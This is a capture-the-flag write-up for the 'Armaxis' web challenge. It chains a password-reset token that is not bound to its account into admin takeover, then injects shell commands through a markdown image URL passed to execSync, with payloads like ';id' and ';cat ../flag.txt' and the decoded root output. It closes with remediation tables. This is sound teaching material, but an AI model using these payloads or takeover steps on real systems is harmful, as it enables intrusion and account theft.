## Table of Contents

- [Enumeration](#enumeration)
    - [Source Code Review](#source-code-review)
- [Account Takeover via Password Reset](#account-takeover-via-password-reset)
- [Command Injection via Markdown](#command-injection-via-markdown)
    - [Exfiltrating Command Output](#exfiltrating-command-output)
    - [Flag](#flag)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Attack Chain

```
Armaxis (Web - Node.js/Express + SQLite)
 └─► Source review: database.js → admin@armaxis.htb seeded with a random password
     └─► Source review: routes/index.js → reset token validated by token only, not bound to account
         └─► POST /register → attacker-controlled account created
             └─► POST /reset-password/request → valid reset token issued to own mailbox
                 └─► POST /reset-password (own token + email=admin@armaxis.htb) → admin password overwritten
                     └─► POST /login → admin session, weapon dispatch unlocked
                         └─► Source review: markdown.js → execSync(`curl -s ${url}`) in the note parser
                             └─► POST /weapons/dispatch note=![x](http://127.0.0.1;id) → OS command injection as root
                                 └─► base64 <img> src → command output exfiltration oracle
                                     └─► cat ../flag.txt → flag
```

# Enumeration

Armaxis is a whitebox web challenge built on Node.js / Express with a SQLite backend. The source code was provided as an archive, so the whole approach was static review first, then targeted exploitation. The application exposed a login form and a mailbox endpoint showing the address `test@email.htb`, which hinted at the intended account and mail flow.

![Armaxis - login form](Images/Armaxis%20-%20login%20form.png)

![Armaxis - mailbox](Images/Armaxis%20-%20mailbox.png)

A user was registered with the mailbox address and the session was established.

![Armaxis - login success](Images/Armaxis%20-%20login%20success.png)

The application also offered a password reset flow. Requesting a reset sent a token to the mailbox.

![Armaxis - reset password](Images/Armaxis%20-%20reset%20password.png)

![Armaxis - code](Images/Armaxis%20-%20code.png)

## Source Code Review

The archive contained the full application. Two files carried the logic that mattered.

`challenge/database.js` seeded an administrative account on first run, with a random 69-byte password, which ruled out brute force or direct login:

```js
await runInsertUser(
  "admin@armaxis.htb",
  `${crypto.randomBytes(69).toString("hex")}`,
  "admin",
);
```

`challenge/routes/index.js` held the password reset handler. The reset record was created against a user id:

```js
await createPasswordReset(user.id, resetToken, expiresAt);
```

But the handler that consumed the token never checked that the token belonged to the account being reset:

```
router.post("/reset-password", async (req, res) => {
  const { token, newPassword, email } = req.body; // Added 'email' parameter
  ...
  const reset = await getPasswordReset(token);        // lookup by token only
  if (!reset) return res.status(400).send("Invalid or expired token.");

  const user = await getUserByEmail(email);           // user from the REQUEST body
  if (!user) return res.status(404).send("User not found.");

  await updateUserPassword(user.id, newPassword);     // resets THAT user's password
  await deletePasswordReset(token);
```

The token was validated for existence and expiry (`getPasswordReset` checks `expires_at > Date.now()`), but the `user_id` stored alongside it was never compared to the account targeted by the `email` parameter. Any valid token could reset any account.

# Account Takeover via Password Reset

The flaw was exploited by using a legitimate token issued for the controlled account, and replaying it against the admin email:

1. Register and own a mailbox (`test@email.htb`).
2. Request a reset for that account and collect the token from the mailbox.
3. Submit that token with `email=admin@armaxis.htb` and a chosen password.

The admin password was overwritten with a known value, and the admin session was obtained.

![Armaxis - admin login](Images/Armaxis%20-%20admin%20login.png)

This unlocked the weapon dispatch feature, restricted to the `admin` role.

![Armaxis - dispatch weapon](Images/Armaxis%20-%20dispatch%20weapon.png)

# Command Injection via Markdown

The dispatch route passed the `note` field through `parseMarkdown` before storing it. `challenge/markdown.js` revealed how that function handled image syntax:

```
const { execSync } = require('child_process');
...
content.replace(/\!\[.*?\]\((.*?)\)/g, (match, url) => {
    const fileContent = execSync(`curl -s ${url}`);
    const base64Content = Buffer.from(fileContent).toString('base64');
    return `<img src="data:image/*;base64,${base64Content}" alt="Embedded Image">`;
});
```

The URL captured from the markdown image syntax `![...](url)` was interpolated directly into a shell command run by `execSync`, which goes through `/bin/sh -c`. No escaping or validation was applied, so any shell metacharacter in the URL was interpreted. The capture group `(.*?)` is non-greedy and stops at the first `)`, so the only constraint on the payload was to avoid a closing parenthesis inside it.

The injection was confirmed with the dispatch form:

```
![x](http://127.0.0.1;id)
```

![Armaxis - dispatch injection](Images/Armaxis%20-%20dispatch%20injection.png)

## Exfiltrating Command Output

The parser embedded the raw output of `execSync` as a base64 `<img>` source, which turned the sink into a built-in output oracle: whatever the injected command wrote to stdout came back base64-encoded in the rendered note. Decoding the `src` returned the command result.

![Armaxis - exfil base64](Images/Armaxis%20-%20exfil%20base64.png)

```
echo 'dWlkPTAocm9vdCkgZ2lkPTAocm9vdCkgZ3JvdXBzPTAocm9vdCksMShiaW4pLDIoZGFlbW9uKSwzKHN5cyksNChhZG0pLDYoZGlzayksMTAod2hlZWwpLDExKGZsb3BweSksMjAoZGlhbG91dCksMjYodGFwZSksMjcodmlkZW8pCg==' | base64 -d
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
```

The command ran as root. One behaviour of the sink is worth noting: a non-zero exit code from the injected command makes `execSync` throw, which lands in the `catch` block and returns `Error loading image` instead of output. A command that reads a missing file therefore returns an error rather than content, so locating the target before reading it mattered.

## Flag

The flag was not in the working directory. Reading it from the parent directory returned a zero exit code and the content came back through the same base64 channel:

```
![x](http://127.0.0.1;cat ../flag.txt)
```

```
echo 'SFRCe200cmtkMHduX2J1Z3NfMW5fdGgzX3cxbGQhfQo=' | base64 -d
HTB{m4rkd0wn_bugs_1n_th3_w1ld!}
```

# Findings

| Finding                                                                           | Severity | Impact                                                                                                                                     | Remediation                                                                                                                |
| --------------------------------------------------------------------------------- | -------- | ------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------- |
| OS command injection in the markdown image parser (`execSync(\`curl -s ${url}`)`) | High     | RCE as root, full host compromise. Precondition: admin role, trivially reachable via Finding #2, so the chain effectively reaches Critical | Remove shell execution; fetch URLs with an HTTP client (`fetch`/`axios`); allowlist and validate the URL                   |
| Password reset token not bound to the target account                              | High     | Takeover of any account, including `admin`, from a self-issued token, with no precondition                                                 | Verify `reset.user_id` matches the resolved user; drop the client-supplied `email`; make tokens single-use and short-lived |
| Passwords stored and compared in cleartext                                        | Medium   | Full credential disclosure on any database read                                                                                            | Hash passwords with bcrypt or argon2 and compare with a constant-time verify                                               |
| Username enumeration on `/reset-password/request`                                 | Low      | Discovery of valid accounts (`404` vs `200`)                                                                                               | Return a generic response whether or not the email exists                                                                  |

# Remediation

|Area|Action|
|---|---|
|Markdown parser|Stop shelling out to `curl`. Use a native HTTP client, enforce an allowlist of schemes and hosts, reject anything with shell metacharacters, and never interpolate user input into a command string|
|Password reset|Resolve the account from the token's stored `user_id` only, remove the `email` body parameter, invalidate the token after use, and keep the short expiry|
|Credential storage|Migrate stored passwords to a slow salted hash (bcrypt/argon2) and verify in constant time|
|Account enumeration|Normalise reset-request responses so existing and non-existing emails are indistinguishable|

# Cleanup

|Item|Action|
|---|---|
|Admin credentials|Restore the admin password (or rotate it) after the overwrite performed during the takeover|
|Test accounts|Remove the attacker-registered user and any `password_resets` rows created during exploitation|
|Weapon notes|Delete the dispatched weapon entries carrying the injection payloads|

<div align="center">
  <img src="Images/Armaxis%20-%20pwned.png" width="600" alt="Armaxis has been Pwned">
</div>
